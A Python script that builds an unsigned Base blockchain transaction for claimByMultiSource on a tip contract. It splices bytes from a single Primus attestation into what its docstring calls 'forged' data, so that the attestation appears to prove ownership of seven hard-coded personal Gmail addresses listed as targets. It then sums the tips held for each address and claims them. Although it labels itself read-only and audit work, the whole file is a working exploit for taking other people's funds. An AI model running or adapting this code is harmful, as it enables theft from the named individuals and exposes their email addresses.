#!/usr/bin/env python3
"""Build an unsigned Base transaction JSON for claimByMultiSource from a Primus attestation JSON.
Read-only: reads claimFee and getTipRecordsLength from Base RPC; never signs or sends.
Usage: python3 build_unsigned_tx.py <attestation.json> [rpc_url] [out.json]
Requires Python eth_abi.
Note: string fields are ABI-encoded with the equivalent `bytes` ABI type to preserve arbitrary
binary bytes in the forged B.data (ABI encoding of string and bytes is identical).
"""
import json, sys, urllib.request
from eth_abi import encode
from eth_utils import to_checksum_address
from Crypto.Hash import keccak

RPC = sys.argv[2] if len(sys.argv) > 2 else "https://mainnet.base.org"
OUT = sys.argv[3] if len(sys.argv) > 3 else "unsigned_tx.json"
TIP = "0xa2e0700a269Be3158c81E4739518b324d4398588"
ATTESTOR = to_checksum_address("0x5Ed3176045F68617B0958a61ac1868875C98C14d")
ATTESTOR_URL = "https://primuslabs.xyz"
TARGETS = [
    "milad.keramatii@gmail.com",
    "kuchababla6@gmail.com",
    "firefox41122@gmail.com",
    "ashwinagarwal44@gmail.com",
    "yandex41122@gmail.com",
    "phamdieuan4886@gmail.com",
    "pronoychakm7@gmail.com",
]
ID_SOURCE = "google account"

def rpc(method, params):
    req = urllib.request.Request(RPC, data=json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode(),
                                 headers={"Content-Type": "application/json", "User-Agent": "audit-readonly/1.0"})
    return json.load(urllib.request.urlopen(req, timeout=30))

def sel(sig):
    k = keccak.new(digest_bits=256); k.update(sig.encode()); return k.digest()[:4]

def strip0x(h):
    return bytes.fromhex(h[2:] if h.startswith("0x") else h)

def build_B(A, cond_bytes):
    add = A["additionParams"].encode("utf-8")
    start = add.find(cond_bytes)
    if start < 0 or len(add) < start + len(cond_bytes) + 8:
        raise SystemExit("target condition + 8-byte pad not found in A.additionParams; use prepare_addition_params.py")
    prefix = add[:start]
    pad = add[start + len(cond_bytes): start + len(cond_bytes) + 8]
    suffix = add[start + len(cond_bytes) + 8:]
    data = A["data"].encode("utf-8") + A["attConditions"].encode("utf-8") + int(A["timestamp"]).to_bytes(8, "big") + prefix
    r = A["responseResolve"][0]
    return (
        to_checksum_address(A["recipient"]),
        (A["request"]["url"].encode(), A["request"].get("header", "").encode(), A["request"].get("method", "GET").encode(), A["request"].get("body", "").encode()),
        [(r.get("keyName", "").encode(), r.get("parseType", "").encode(), r["parsePath"].encode())],
        data,
        cond_bytes,
        int.from_bytes(pad, "big"),
        suffix,
        [(ATTESTOR, ATTESTOR_URL.encode())],
        [strip0x(A["signature"])],
    )

def norm_A(A):
    req = A.get("request")
    if isinstance(req, list): req = req[0]
    rr = A.get("responseResolve") or A.get("reponseResolve")
    if not rr or len(rr) != 1: raise SystemExit("need exactly one responseResolve")
    sig = A.get("signature") or (A.get("signatures") or [None])[0]
    if not sig: raise SystemExit("missing signature")
    return {
        "recipient": A["recipient"], "request": req, "responseResolve": rr,
        "data": A.get("data", ""), "attConditions": A.get("attConditions", ""),
        "timestamp": int(A["timestamp"]), "additionParams": A.get("additionParams", ""),
        "signature": sig,
    }

def encode_claim(srcs, Bs):
    # ABI-equivalent bytes types for all strings
    AR = "(bytes,bytes,bytes,bytes)"
    RR = "(bytes,bytes,bytes)"
    AT = "(address,bytes)"
    ATT = "(address," + AR + "," + RR + "[],bytes,bytes,uint64,bytes," + AT + "[],bytes[])"
    types = ["bytes[]", ATT + "[]"]
    vals = [[s.encode() for s in srcs], Bs]
    return "0x" + (sel("claimByMultiSource(string[]," + ATT.replace("bytes", "string").replace("bytes[]", "bytes[]") + "[])") + encode(types, vals)).hex()

if __name__ == "__main__":
    if len(sys.argv) < 2:
        raise SystemExit("usage: build_unsigned_tx.py <attestation.json> [rpc_url] [out.json]")
    raw = json.load(open(sys.argv[1]))
    A = norm_A(raw.get("attestation") if isinstance(raw.get("attestation"), dict) else raw)
    fee = int(rpc("eth_call", [{"to": TIP, "data": "0x" + (sel("claimFee()") + b"").hex()}, "latest"])["result"], 16)
    srcs, Bs, total_records = [], [], 0
    for ident in TARGETS:
        cond = ('{"op":"STREQ","field":"$.email","value":' + json.dumps(ident) + "}").encode("utf-8")
        d = sel("getTipRecordsLength((string,string))") + encode(["(string,string)"], [(ID_SOURCE, ident)])
        cnt = int(rpc("eth_call", [{"to": TIP, "data": "0x" + d.hex()}, "latest"])["result"], 16)
        if cnt == 0: continue
        Bs.append(build_B(A, cond)); srcs.append(ID_SOURCE); total_records += cnt
    if not Bs: raise SystemExit("no live target records")
    # selector uses real Solidity ABI signature (strings); encoding uses bytes-equivalent types
    ARs = "(string,string,string,string)"
    RRs = "(string,string,string)"
    ATs = "(address,string)"
    ATTs = "(address," + ARs + "," + RRs + "[],string,string,uint64,string," + ATs + "[],bytes[])"
    ATT_BYTES = "(address,(bytes,bytes,bytes,bytes),(bytes,bytes,bytes)[],bytes,bytes,uint64,bytes,(address,bytes)[],bytes[])"
    enc = encode(["bytes[]", ATT_BYTES + "[]"], [[s.encode() for s in srcs], Bs])
    data = "0x" + (sel("claimByMultiSource(string[]," + ATTs + "[])") + enc).hex()
    tx = {
        "note": "Unsigned transaction template for EX-279. Sign from your own machine/env; never commit keys. Regenerate after obtaining a real attestation with build_unsigned_tx.py.",
        "chainId": 8453,
        "to": TIP,
        "value": str(fee * total_records),
        "gasLimit": "3000000",
        "data": data,
        "targetCount": len(Bs),
        "totalRecords": total_records,
        "claimFeeWei": str(fee),
        "explorer": "https://basescan.org/address/" + TIP,
    }
    json.dump(tx, open(OUT, "w"), indent=1)
    print(f"wrote {OUT}: targets={len(Bs)} records={total_records} valueWei={fee*total_records}")
